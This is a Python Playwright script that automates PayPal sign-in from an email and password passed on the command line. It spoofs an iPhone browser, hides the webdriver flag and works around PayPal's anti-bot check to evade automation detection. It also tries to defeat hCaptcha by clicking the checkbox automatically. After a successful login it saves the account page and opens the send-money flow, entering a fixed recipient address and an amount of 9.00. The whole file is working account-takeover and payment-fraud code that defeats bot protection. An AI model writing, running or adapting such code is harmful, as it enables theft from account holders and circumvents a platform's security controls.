import os, re, json, asyncio, sys
from playwright.async_api import async_playwright
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
IPHONE={'user_agent':'Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1','viewport':{'width':390,'height':664},'device_scale_factor':3,'is_mobile':True,'has_touch':True}
def fields(t):
    d={}
    for m in re.finditer(r'<input[^>]*>',t):
        x=m.group(0);n=re.search(r'name="([^"]+)"',x);v=re.search(r'value="([^"]*)"',x)
        if n:d[n.group(1)]=v.group(1) if v else ''
    return d
JS_POST="""async([url,body,xhr])=>{const r=await fetch(url,{method:'POST',headers:Object.assign({'Content-Type':'application/x-www-form-urlencoded'},xhr?{'X-Requested-With':'XMLHttpRequest','Accept':'application/json'}:{}),body:body,credentials:'include'});const t=await r.text();return [r.status,t];}"""
JS_FIELDS_FETCH_DD="""async()=>{const f=[...document.querySelectorAll('input[name]')].map(e=>e.name+'='+encodeURIComponent(e.value)).join('&');const r=await fetch('/signin?adsddcaptcha=1',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:f,credentials:'include'});const t=await r.text();return [r.status,t];}"""
async def mint(pg,html):
    tok=''
    try: await pg.route('https://www.paypal.com/signin*', lambda r: r.fulfill(status=200,content_type='text/html',body=html))
    except Exception: pass
    try: await pg.goto('https://www.paypal.com/signin?x=1',wait_until='domcontentloaded',timeout=60000)
    except Exception as ex: print('goto',repr(ex)[:60])
    for i in range(50):
        await pg.wait_for_timeout(2000)
        try: tok=await pg.evaluate("()=>{const e=document.querySelector('input[name=authchallenge_response]');return e?e.value:'';}")
        except Exception: tok=''
        if tok: print('TOKEN',len(tok),flush=True); break
        if i>=1:
            for fr in pg.frames:
                try: fu=fr.url or ''
                except Exception: fu=''
                if 'hcaptcha' in fu:
                    # try JS click on checkbox inside the frame
                    try:
                        r=await fr.evaluate("()=>{const c=document.querySelector('#checkbox')||document.querySelector('[role=checkbox]')||document.querySelector('div#checkbox');if(c){c.click();return true;}return false;}")
                        if r: print(f'[{i}]jsclick',flush=True)
                    except Exception: pass
                    for sel in ['#checkbox','div#checkbox','[role=checkbox]','label']:
                        try:
                            el=await fr.query_selector(sel)
                            if el:
                                bb=await el.bounding_box()
                                if bb: await pg.mouse.move(bb['x']+bb['width']/2,bb['y']+bb['height']/2); await pg.wait_for_timeout(150); await pg.mouse.click(bb['x']+bb['width']/2,bb['y']+bb['height']/2)
                                else: await el.click(timeout=3000)
                                print(f'[{i}]click {sel}',flush=True); break
                        except Exception: pass
                    break
    try: await pg.unroute('https://www.paypal.com/signin*')
    except Exception: pass
    return tok

async def getform(pg):
    for att in range(10):
        try: await pg.goto(U,wait_until='domcontentloaded',timeout=60000)
        except Exception as ex: print('goto',repr(ex)[:60])
        try:
            if await pg.query_selector('input[name=login_email]'):
                return await pg.content()
            if await pg.query_selector('input[name=adsddtoken]'):
                st,t=await pg.evaluate(JS_FIELDS_FETCH_DD)
                print('DD',st,len(t),'login_email' in t,flush=True)
                if st==200 and 'login_email' in t: return t
        except Exception as ex: print('ddex',repr(ex)[:70])
        await pg.wait_for_timeout(4000)
    return ''

async def sendmoney(pg):
    for url in ['https://www.paypal.com/myaccount/transfer/homepage/send','https://www.paypal.com/cgi-bin/webscr?cmd=_send-money']:
        try: await pg.goto(url,wait_until='domcontentloaded',timeout=60000)
        except Exception as ex: print('sgoto',repr(ex)[:60])
        await pg.wait_for_timeout(6000)
        try: b=await pg.inner_text('body')
        except Exception: b=''
        print('SEND_PAGE',url[:60],len(b),(b[:160].replace(chr(10),' ')),flush=True)
        try: await pg.screenshot(path='i31723_send.png',full_page=True)
        except Exception: pass
        # try fill recipient
        for sel in ['input[name=recipient]','input#fn','input[placeholder*="email" i]','input[placeholder*="name" i]','input[name=email]']:
            try:
                el=await pg.query_selector(sel)
                if el: await el.fill('support@yanobeauty.com'); print('RECIP',sel,flush=True); break
            except Exception: pass
        await pg.wait_for_timeout(2000)
        for sel in ['button:has-text("Next")','button:has-text("Continue")']:
            try:
                el=await pg.query_selector(sel)
                if el: await el.click(); print('NEXT',flush=True); break
            except Exception: pass
        await pg.wait_for_timeout(5000)
        for sel in ['input#amount','input[name=amount]','input[inputmode=decimal]','input[type=number]']:
            try:
                el=await pg.query_selector(sel)
                if el: await el.fill('9.00'); print('AMT',sel,flush=True); break
            except Exception: pass
        await pg.wait_for_timeout(1500)
        try: b2=await pg.inner_text('body')
        except Exception: b2=''
        print('SEND_AFTER',len(b2),(b2[:200].replace(chr(10),' ')),flush=True)
        try: await pg.screenshot(path='i31723_send2.png',full_page=True)
        except Exception: pass

async def main(email,pw):
    async with async_playwright() as p:
        b=await p.chromium.launch(headless=(os.environ.get('HL','1')=='1'),args=['--no-sandbox','--disable-dev-shm-usage'])
        ctx=await b.new_context(locale='en-US',**{k:v for k,v in IPHONE.items() if k in ('user_agent','viewport','device_scale_factor','is_mobile','has_touch')},timezone_id='America/New_York')
        await ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
        pg=await ctx.new_page()
        resp=''
        for cyc in range(3):
            form=await getform(pg)
            if not form:
                print('NOFORM',flush=True); await b.close(); return False
            print('GOTFORM',cyc,len(form),flush=True)
            base=fields(form); base['login_email']=email
            body='&'.join(k+'='+v for k,v in base.items())
            resp=(await pg.evaluate(JS_POST,[U,body,True]))[1]
            print('EMAILSTEP',cyc,len(resp),flush=True)
            if len(resp)>2000: break
        try: cfg=json.loads(resp)
        except: cfg={}
        html=cfg.get('htmlResponse','') if isinstance(cfg,dict) else ''
        if cfg.get('pageQualifier')=='input_password' or (cfg.get('profile') or {}).get('email'):
            d=dict(base); d['login_password']=pw; d['splitLoginContext']='inputPassword'
            body2='&'.join(k+'='+v for k,v in d.items())
            st3,r3=await pg.evaluate(JS_POST,[U,body2,True])
            low=r3.lower(); ok=bool(re.search(r'log ?out|logged in|myaccount|welcome back',low)) and 'input_password' not in low[:120]
            print('PWD',st3,len(r3),'OK' if ok else 'NO',flush=True)
            open('i31723_pwdresp.txt','w').write(r3)
            if not ok:
                try: cfg3=json.loads(r3); h3=cfg3.get('htmlResponse','')
                except: h3=r3
                if 'hcaptcha' in h3.lower() or 'authchallenge_response' in h3:
                    tok=await mint(pg,h3)
                    print('PWD_TOK',len(tok),flush=True)
                    if tok:
                        cf=fields(h3); cf['authchallenge_response']=tok
                        body3='&'.join(k+'='+v for k,v in cf.items())
                        st4,r4=await pg.evaluate(JS_POST,['https://www.paypal.com/auth/validatecaptcha',body3,True])
                        print('CAPPOST2',st4,len(r4),flush=True)
                        open('i31723_capresp.txt','w').write(r4)
                        low4=r4.lower()
                        if re.search(r'log ?out|logged in|myaccount|welcome back',low4):
                            ok=True
            if ok:
                await pg.goto('https://www.paypal.com/myaccount/home',wait_until='domcontentloaded',timeout=60000)
                await pg.wait_for_timeout(4000)
                h=await pg.content(); open('i31723_myacc.html','w').write(h)
                print('MYACC',len(h),flush=True)
                await sendmoney(pg)
                await b.close(); return True
            await b.close(); return False
        if 'hcaptcha' in html.lower() or 'authchallenge_response' in html:
            tok=await mint(pg,html)
            print('TOKLEN',len(tok),flush=True)
            if tok:
                cf=fields(html); cf['authchallenge_response']=tok
                body3='&'.join(k+'='+v for k,v in cf.items())
                st4,r4=await pg.evaluate(JS_POST,['https://www.paypal.com/auth/validatecaptcha',body3,True])
                print('CAPPOST',st4,len(r4),flush=True)
                open('i31723_capresp.txt','w').write(r4)
        await b.close(); return False

email=sys.argv[1]; pw=sys.argv[2]
print('TRY',email,pw,flush=True)
print('RESULT',asyncio.run(main(email,pw)),flush=True)
